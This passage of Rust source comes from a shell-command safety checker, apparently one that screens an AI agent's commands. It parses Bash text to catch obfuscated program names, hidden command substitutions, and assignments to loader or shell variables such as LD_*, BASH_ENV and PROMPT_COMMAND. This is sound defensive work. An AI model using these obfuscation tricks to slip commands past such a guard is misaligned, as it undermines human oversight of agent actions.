        if !expansion || parameter_expansion_runs_a_command(&characters[index..]) {
            out.push(characters[index]);
            index += 1;
            continue;
        }
        out.push('x');
        index += 2;
        let mut depth = 1usize;
        while index < characters.len() && depth > 0 {
            match characters[index] {
                '{' => depth += 1,
                '}' => depth -= 1,
                _ => {}
            }
            index += 1;
        }
    }
    out
}

/// Bash runs a command substitution nested in a default value, as in
/// `${UNSET:-$(tool)}`. Masking the whole `${...}` would hide that program.
fn parameter_expansion_runs_a_command(characters: &[char]) -> bool {
    let mut depth = 1usize;
    let mut index = 2;
    while index < characters.len() && depth > 0 {
        if characters[index] == '`'
            || (characters[index] == '$' && characters.get(index + 1) == Some(&'('))
        {
            return true;
        }
        match characters[index] {
            '{' => depth += 1,
            '}' => depth -= 1,
            _ => {}
        }
        index += 1;
    }
    false
}

/// An expansion glued to the characters beside it spells a word the text does
/// not hold. `find . -exec ${X}er ps {} +` runs docker when `X` is `dock`, and
/// nothing a floor can read names it, so a command carrying one keeps its
/// evaluation failure. An expansion standing as its own word, or beside a
/// separator such as `/` or `=`, names no program the text is hiding. Neither
/// does one inside the value a statement assigns, `g=src/${f}.ts`: the
/// assignment read (see `expansion::glued`) answers for that value, as it does
/// for `g=src/$f.ts`.
fn expansion_builds_a_word(text: &str) -> bool {
    let characters: Vec<char> = text.chars().collect();
    for (at, _) in text.match_indices("${") {
        if expansion::glued::starts_a_statement_value(text, at) {
            continue;
        }
        let start = text[..at].chars().count();
        if start > 0 && glues_a_word(characters[start - 1]) {
            return true;
        }
        let Some(close) = characters[start..]
            .iter()
            .position(|character| *character == '}')
        else {
            return true;
        };
        if characters
            .get(start + close + 1)
            .copied()
            .is_some_and(glues_a_word)
        {
            return true;
        }
    }
    false
}

/// A character the shell joins to the expansion beside it. Quotes and a
/// backslash join too: `"dock"${X}`, `${X}"er"` and `${X}\er` are each one
/// word, so the program they name is not in the text either.
fn glues_a_word(character: char) -> bool {
    character.is_alphanumeric()
        || matches!(character, '_' | '-' | '.' | '$' | '}' | '"' | '\'' | '\\')
}

fn synthesizes_program(literal: &str, sourced: bool) -> bool {
    let plain = expansion::as_plain_parameters(literal);
    let read = substitution_operands::as_operands(&plain);
    let plain = read.unwrap_or(plain);
    let masked = mask_double_quoted_separators(&without_case_labels(&plain));
    let mut words = command_words(&masked).filter(|word| !is_assignment(word));
    words.any(|word| {
        !matches!(
            word,
            "for" | "case" | "select" | "in" | "done" | "fi" | "esac" | "[" | "[["
        ) && ((word == "." && !sourced) || word.contains(['$', '*', '?', '[']))
    })
}

/// The text with command separators inside double quotes made ordinary, so a
/// quoted regex such as `"^@@|^[+-]"` stays one argument instead of starting
/// a fake command word. Expansion characters stay in place, so `"$cmd"` in a
/// command position is still seen, and a quoted span holding a command
/// substitution is left untouched because its commands still run. That
/// includes `$(...)`, backticks, and Bash's `${ cmd; }` / `${| cmd; }` form.
fn mask_double_quoted_separators(literal: &str) -> String {
    mask_double_quoted(literal, false)
}

/// The text with every double-quoted span reduced to one word: the separators
/// `mask_double_quoted_separators` masks, and its spaces too.
///
/// The shell splits no words inside double quotes, so `PS1="(${NAME}) ${PS1-}"`
/// is a single assignment. Splitting it on the space reads `${PS1-}` as a word
/// in command position, which is how an ordinary activation script looked like
/// a file that builds a command name at run time.
fn mask_double_quoted_words(literal: &str) -> String {
    mask_double_quoted(literal, true)
}

fn mask_double_quoted(literal: &str, words: bool) -> String {
    let mut out = String::with_capacity(literal.len());
    let mut span: Option<String> = None;
    let mut escaped = false;
    for character in literal.chars() {
        let Some(quoted) = span.as_mut() else {
            out.push(character);
            if escaped {
                escaped = false;
            } else if character == '\\' {
                escaped = true;
            } else if character == '"' {
                span = Some(String::new());
            }
            continue;
        };
        if escaped {
            escaped = false;
        } else if character == '\\' {
            escaped = true;
        } else if character == '"' {
            out.push_str(&mask_span(quoted, words));
            out.push(character);
            span = None;
            continue;
        }
        quoted.push(character);
    }
    if let Some(quoted) = span {
        out.push_str(&quoted);
    }
    out
}

fn span_runs_a_command(quoted: &str) -> bool {
    quoted.contains("$(")
        || quoted.contains('`')
        || crate::parser_brace_command::brace_runs_a_command(quoted)
}

fn mask_span(quoted: &str, words: bool) -> String {
    if span_runs_a_command(quoted) {
        return quoted.to_owned();
    }
    quoted
        .chars()
        .map(|character| match character {
            ';' | '&' | '|' | '(' | ')' | '{' | '}' | '\n' => 'x',
            ' ' | '\t' if words => 'x',
            other => other,
        })
        .collect()
}

/// The leading assignments and first word of each simple command, after
/// any shell keyword that takes a command position.
fn command_words(literal: &str) -> impl Iterator<Item = &str> {
    leading_words(literal).map(|(word, _)| word)
}

/// [`command_words`], each paired with whether its statement holds only
/// assignments, so that none of them is a prefix to a program's environment.
fn leading_words(literal: &str) -> impl Iterator<Item = (&str, bool)> {
    pieces_leading_words(
        literal
            .split(|character: char| {
                matches!(
                    character,
                    ';' | '&' | '|' | '(' | ')' | '{' | '}' | '\n' | '`'
                )
            })
            .collect(),
    )
}

/// The leading words of each piece, as [`leading_words`] reads them.
fn pieces_leading_words(pieces: Vec<&str>) -> impl Iterator<Item = (&str, bool)> {
    pieces.into_iter().flat_map(|piece| {
        let words = piece
            .split_whitespace()
            .skip_while(|word| SHELL_PREFIXES.contains(word));
        let mut leading = Vec::new();
        let mut standalone = true;
        for word in words {
            leading.push(word);
            if !is_assignment(word) {
                standalone = false;
                break;
            }
        }
        leading.into_iter().map(move |word| (word, standalone))
    })
}

/// The pieces of `literal` between command separators the shell acts on, for
/// [`moves_data`] alone: it refuses a substitution or a backtick first, so a
/// double-quoted span holds nothing the shell would run. A
/// separator inside double quotes is part of a word: in
/// `hol-guard command explain "grep -E 'a|token=' f"` the `|` is a character
/// of the argument, so `token=` after it starts no command. Reading it as a
/// pipe made that text an assignment of a credential name, which refused the
/// review floor and blocked the command with no approval left to give it.
fn command_pieces(literal: &str) -> Vec<&str> {
    let mut pieces = Vec::new();
    let (mut start, mut double, mut single, mut escaped) = (0, false, false, false);
    for (index, character) in literal.char_indices() {
        if escaped {
            escaped = false;
        } else if single {
            single = character != '\'';
        } else if character == '\\' {
            escaped = true;
        } else if character == '"' {
            double = !double;
        } else if character == '\'' && !double {
            single = true;
        } else if !double
            && matches!(
                character,
                ';' | '&' | '|' | '(' | ')' | '{' | '}' | '\n' | '`'
            )
        {
            pieces.push(&literal[start..index]);
            start = index + character.len_utf8();
        }
    }
    pieces.push(&literal[start..]);
    pieces
}

/// `server=$!`: the process ID of the job just backgrounded, saved so a later
/// `kill $server` stops it. `rc=$?` saves the exit status of the command just
/// run, so a polling loop can test it: `until gh pr checks 1; rc=$?; [ $rc
/// -ne 8 ]; do sleep 60; done` blocked outright, with no approval left to give
/// it, while the same loop without the saved status reached review. A number
/// moves no data, unless the name is one the shell or loader reads. A saved
/// status also refuses every name `ordinary_name` refuses, except the
/// lowercase `status` zsh itself ties to `$?`, which no program reads.
fn saves_job_pid(word: &str) -> bool {
    word.split_once('=')
        .is_some_and(|(name, value)| match value {
            "$!" => {
                !matches!(
                    name,
                    "PATH"
                        | "IFS"
                        | "HOME"
                        | "CDPATH"
                        | "ENV"
                        | "BASH_ENV"
                        | "PS4"
                        | "PROMPT_COMMAND"
                ) && !name.starts_with("LD_")
                    && !name.starts_with("DYLD_")
            }
            "$?" => name == "status"
                || crate::pretool::generic::chain_literals::shell_variable::ordinary_shell_variable(
                    name,
                ),
            _ => false,
        })
}

/// `IFS= read -r line`: an assignment that names a value of nothing at all.
/// The shell sets the name to the empty string, so no text arrives through it
/// and nothing the command does not already show can be carried by it. The
/// canonical line reader is spelled this way, and reading the prefix as data
/// movement left `while IFS= read -r line; do ...; done < list.txt` blocked
/// outright with no approval left to give it, while the same loop without the
/// prefix reached review. A name the shell or loader itself reads keeps its
/// signal: emptying `PATH` is a change of its own, and so is emptying a name
/// that decides which files a pattern reaches or which options the shell runs
/// under. `GLOBIGNORE` is read as glob-changing wherever it is set, so an
/// empty one has to keep the same signal here rather than slipping past as a
/// prefix that carries nothing.
fn assigns_nothing(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, value)| {
        matches!(value, "" | "''" | "\"\"")
            && !matches!(
                name,
                "PATH"
                    | "HOME"
                    | "CDPATH"
                    | "ENV"
                    | "BASH_ENV"
                    | "PS4"
                    | "PROMPT_COMMAND"
                    | "GLOBIGNORE"
                    | "SHELLOPTS"
                    | "BASHOPTS"
            )
            && !name.starts_with("LD_")
            && !name.starts_with("DYLD_")
    })
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

#[path = "native_command_unmodeled_prefix.rs"]
mod prefix;

#[cfg(test)]
#[path = "native_command_unmodeled_looked_up_program_tests.rs"]
mod looked_up_program_tests;
#[cfg(test)]
#[path = "native_command_unmodeled_tests.rs"]
mod tests;

#[cfg(test)]
#[path = "native_command_unmodeled_sourced_tests.rs"]
mod sourced_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_bounded_tests.rs"]
mod bounded_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_env_here_string_tests.rs"]
mod env_here_string_tests;

#[path = "native_command_unmodeled_export_settings.rs"]
mod export_settings;

#[path = "native_command_unmodeled_shown_settings.rs"]
mod shown_settings;
pub(crate) use shown_settings::hands_over_a_looked_up_setting;

#[cfg(test)]
#[path = "native_command_unmodeled_fed_program_tests.rs"]
mod fed_program_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_heredoc_lead_tests.rs"]
mod heredoc_lead_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_heredoc_quoted_tests.rs"]
mod heredoc_quoted_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_locate_read_tests.rs"]
mod locate_read_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_export_redirect_tests.rs"]
mod export_redirect_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_looked_up_settings_tests.rs"]
mod looked_up_settings_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_env_prefix_line_tests.rs"]
mod env_prefix_line_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_quiet_settings_tests.rs"]
mod quiet_settings_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_fd_exec_tests.rs"]
mod fd_exec_tests;

// A Windows shell keeps an unquoted backslash literal, so the evaluator refuses
// `$'…'` there rather than read it a second way; these vectors are POSIX-only.
#[cfg(all(test, not(windows)))]
#[path = "native_command_unmodeled_ansi_c_tests.rs"]
mod ansi_c_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_funsub_tests.rs"]
mod funsub_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_prefix_tests.rs"]
mod prefix_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_syntax_check_tests.rs"]
mod syntax_check_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_operands_tests.rs"]
mod operands_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_expansion_tests.rs"]
mod expansion_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_expansion_copy_tests.rs"]
mod expansion_copy_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_ordinary_shapes_tests.rs"]
mod ordinary_shapes_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_clock_tests.rs"]
mod clock_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_tree_group_tests.rs"]
mod tree_group_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_quoted_angle_tests.rs"]
mod quoted_angle_tests;
#[cfg(test)]
#[path = "native_command_unmodeled_substitution_tests.rs"]
mod substitution_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_parameter_input_tests.rs"]
mod parameter_input_tests;
#[cfg(test)]
#[path = "native_command_unmodeled_substitution_loop_tests.rs"]
mod substitution_loop_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_substitution_script_tests.rs"]
mod substitution_script_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_declared_tests.rs"]
mod declared_tests;
#[cfg(test)]
#[path = "native_command_unmodeled_exported_substitution_tests.rs"]
mod exported_substitution_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_shell_variable_tests.rs"]
mod shell_variable_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_heredoc_substitution_tests.rs"]
mod heredoc_substitution_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_home_program_tests.rs"]
mod home_program_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_derived_binding_tests.rs"]
mod derived_binding_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_quoted_dollar_tests.rs"]
mod quoted_dollar_tests;

#[cfg(test)]
#[path = "native_command_unmodeled_composed_tests.rs"]
mod composed_tests;
#[cfg(test)]
pub(crate) use composed_tests::{REVIEWED_AS_SCRIPTS, REVIEWED_IN_ORDER};

/// `command` with each escape-free ANSI-C word written single-quoted, and
/// each `${NAME:-$(...)}` written as the substitution it holds (see
/// `substitution::with_default_substitutions_plain`), and no conflict marker
/// left to read as a heredoc, and no array filled from one lookup (see
/// `array_fill`).
fn with_plain_ansi_c_words(command: &CanonicalCommandV1) -> Option<CanonicalCommandV1> {
    let mut plain = command.clone();
    plain.normalized_text = substitution::with_default_substitutions_plain(
        &crate::shell_plain_ansi_c::with_plain_ansi_c(&quoted_angles::with_plain_conflict_markers(
            &command.normalized_text,
        )),
    )?;
    plain.normalized_text = array_fill::with_plain_array_fills(&plain.normalized_text);
    Some(plain)
}
